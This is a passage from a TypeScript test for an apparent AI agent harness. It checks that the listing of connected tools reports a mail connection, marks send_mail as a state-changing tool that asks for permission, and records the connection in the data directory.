    await env.api("", { text: "what may you do?" });
    await until(env.turnOver);
    const found = JSON.parse(env.results[0]!.text.split("\n")[0]!) as Record<string, unknown>[];
    expect(found[0]).toMatchObject({
      connection: "mail",
      tool: "send_mail",
      does: "changes things",
      setting: "asks",
      input: { type: "object" },
    });
    const all = JSON.parse(env.results[1]!.text.split("\n")[0]!) as Record<string, unknown>[];
    expect(all).toHaveLength(16);
    expect(all[0]).not.toHaveProperty("input");
    expect(env.results[1]!.text).toContain("Ask with a query");
    // The call's description names the tools, from the list kept in the data dir.
    const desc = env.serving.connections.brainTools()[1]!.description;
    expect(desc).toContain("mail (list_unread, search_mail");
    expect(existsSync(join(env.data, "connections", "mail.json"))).toBe(true);
  });
});
